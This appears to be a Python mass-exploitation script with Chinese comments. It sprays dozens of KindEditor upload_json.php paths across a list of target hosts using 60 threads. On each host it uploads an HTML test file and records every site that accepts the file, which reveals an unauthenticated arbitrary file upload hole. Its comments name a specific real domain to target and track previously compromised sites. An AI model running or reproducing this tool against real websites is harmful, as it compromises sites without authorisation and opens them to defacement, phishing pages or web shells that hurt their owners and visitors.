import requests
import urllib3
import tldextract
from concurrent.futures import ThreadPoolExecutor
import os
from urllib.parse import urlparse

# 禁用 HTTPS 警告
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ================= 配置区 =================
INPUT_FILE = "targets.txt"  # 你的资产文件
SUCCESS_FILE = "success.txt"  # 结果保存文件
THREADS = 60  # 线程数，可根据带宽调大
TIMEOUT = (3, 7)  # (连接超时, 读取超时)

# 核心路径字典
SCAN_PATHS = [
    "/kindeditor/php/upload_json.php?dir=file",
    "/admin/kindeditor/php/upload_json.php?dir=file",
    "/static/kindeditor/php/upload_json.php?dir=file",
    "/Public/kindeditor/php/upload_json.php?dir=file",
    "/assets/kindeditor/php/upload_json.php?dir=file",
    "/js/kindeditor/php/upload_json.php?dir=file",
    "/include/kindeditor/php/upload_json.php?dir=file",
    "/manage/kindeditor/php/upload_json.php?dir=file",
    #新增加
    "/KindEditor/php/upload_json.php?dir=file",
    "/common/kindeditor/php/upload_json.php?dir=file",
    "/editor/kindeditor/php/upload_json.php?dir=file",
    "/vender/kindeditor/php/upload_json.php?dir=file",
    "/plugins/kindeditor/php/upload_json.php?dir=file",
    # 后台管理目录扩展
    "/admin/editor/kindeditor/php/upload_json.php?dir=file",
    "/admin/plugins/kindeditor/php/upload_json.php?dir=file",
    "/manage/editor/kindeditor/php/upload_json.php?dir=file",
    "/cms/kindeditor/php/upload_json.php?dir=file",
    # 框架类目录
    "/App/kindeditor/php/upload_json.php?dir=file",
    "/Data/kindeditor/php/upload_json.php?dir=file",
    "/Resource/kindeditor/php/upload_json.php?dir=file",
    "/kindeditor/php/upload_json.php?dir=file",
    # "/kindeditor/asp.net/upload_json.ashx?dir=file",
    # "/kindeditor/jsp/upload_json.jsp?dir=file",
    # "/kindeditor/asp/upload_json.asp?dir=file",
    "/uploadfile/php/upload_json.php?dir=file",
    "/uploadfile/upload_json.php?dir=file",
    "/uploadfile/asp.net/upload_json.ashx?dir=file",
    # "/editor/asp.net/upload_json.ashx?dir=file",
    "/editor/php/upload_json.php?dir=file",
    "/admin/editor/php/upload_json.php?dir=file",
    "/includes/kindeditor/php/upload_json.php?dir=file",
    #ASP
#     # ASP.NET (IIS 常见方案)
#     "/kindeditor/asp.net/upload_json.ashx?dir=file",
#     "/editor/asp.net/upload_json.ashx?dir=file",
#     "/uploadfile/asp.net/upload_json.ashx?dir=file",
#     "/admin/kindeditor/asp.net/upload_json.ashx?dir=file",
#     "/Public/kindeditor/asp.net/upload_json.ashx?dir=file",
#     # 经典 ASP (老旧系统常见)
#     "/kindeditor/asp/upload_json.asp?dir=file",
#     "/editor/asp/upload_json.asp?dir=file",
#     "/uploadfile/asp/upload_json.asp?dir=file",
#     "/admin/kindeditor/asp/upload_json.asp?dir=file",
#     # IIS 伪静态/自定义路径
#     "/upload_json.ashx?dir=file",
#     "/Common/upload_json.ashx?dir=file",
#     "/Controls/kindeditor/asp.net/upload_json.ashx?dir=file"
# # 专门针对 rbc.cn 这种自定义目录的
#     "/img/asp.net/upload_json.ashx?dir=file",
#     "/img/php/upload_json.php?dir=file",
#     "/img/upload/asp.net/upload_json.ashx?dir=file",
#     "/img/upload/php/upload_json.php?dir=file",
#     "/wxadmin/asp.net/upload_json.ashx?dir=file",
]



# ==========================================
def get_host(url):
    """统一提取域名/IP，用于去重比对"""
    if not url.startswith('http'):
        url = 'http://' + url
    try:
        return urlparse(url).netloc.lower()
    except:
        return url.lower()
def verify_target(host):
    """单目标探测逻辑"""
    host = host.strip()
    if not host: return

    # 统一协议头
    if not host.startswith('http'):
        base_url = 'http://' + host
    else:
        base_url = host
    base_url = base_url.rstrip('/')

    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
    }

    # 模拟上传的测试内容
    test_files = {'imgFile': ('verify.html', '<h1>Check_Success</h1>', 'text/html')}
    for path in SCAN_PATHS:
        target_url = base_url + path
        try:
            # 发送 Post 请求进行实测
            r = requests.post(target_url, headers=headers, files=test_files, timeout=TIMEOUT, verify=False,
                              allow_redirects=False)
            # 关键特征：返回 200 且 JSON 包含 error:0
            if r.status_code == 200 and '"error":0' in r.text:
                try:
                    res_json = r.json()
                    upload_path = res_json.get('url', 'Unknown')
                    result_msg = f"[!!!] SUCCESS: {target_url} -> {upload_path}--->{path}"
                    print(result_msg)

                    with open(SUCCESS_FILE, "a", encoding="utf-8") as f:
                        f.write(target_url + "\n")
                    return  # 一个站只要一个路径成功就撤
                except:
                    continue
        except Exception:
            continue


def main():
    if not os.path.exists(INPUT_FILE):
        print(f"[!] 找不到文件: {INPUT_FILE}")
        return
    success_hosts = set()
    if os.path.exists("ls.txt"):  # 假设你的成功列表叫 ls.txt
        with open("ls.txt", "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                host = get_host(line.strip())
                if host:
                    success_hosts.add(host)
        print(f"[*] 已从 ls.txt 加载 {len(success_hosts)} 个历史成功域名，准备跳过...")

    # 读取并进行根域名初步去重，防止浪费线程
    with open(INPUT_FILE, "r", encoding="utf-8", errors="ignore") as f:
        raw_lines = f.readlines()

    # unique_targets = list(set([line.strip() for line in raw_lines if line.strip()]))
    initial_targets = list(set([line.strip() for line in raw_lines if line.strip()]))
    unique_targets = [
        target for target in initial_targets
        if get_host(target) not in success_hosts
    ]
    # 计算跳过了多少个
    skipped_count = len(initial_targets) - len(unique_targets)
    if skipped_count > 0:
        print(f"[*] 自动跳过 {skipped_count} 个已存在于 ls.txt 的目标")

    if not unique_targets:
        print("[!] 没有剩余可扫描的目标，程序退出。")
        return
    print(f"[*] 成功加载 {len(unique_targets)} 个目标，启动 {THREADS} 线程进行探测...")
    print(f"[*] 结果将实时写入 {SUCCESS_FILE}\n")
    # 使用线程池并发探测
    with ThreadPoolExecutor(max_workers=THREADS) as executor:
        executor.map(verify_target, unique_targets)

    print(f"\n[*] 扫描结束。请检查 {SUCCESS_FILE}")


if __name__ == "__main__":
    main()
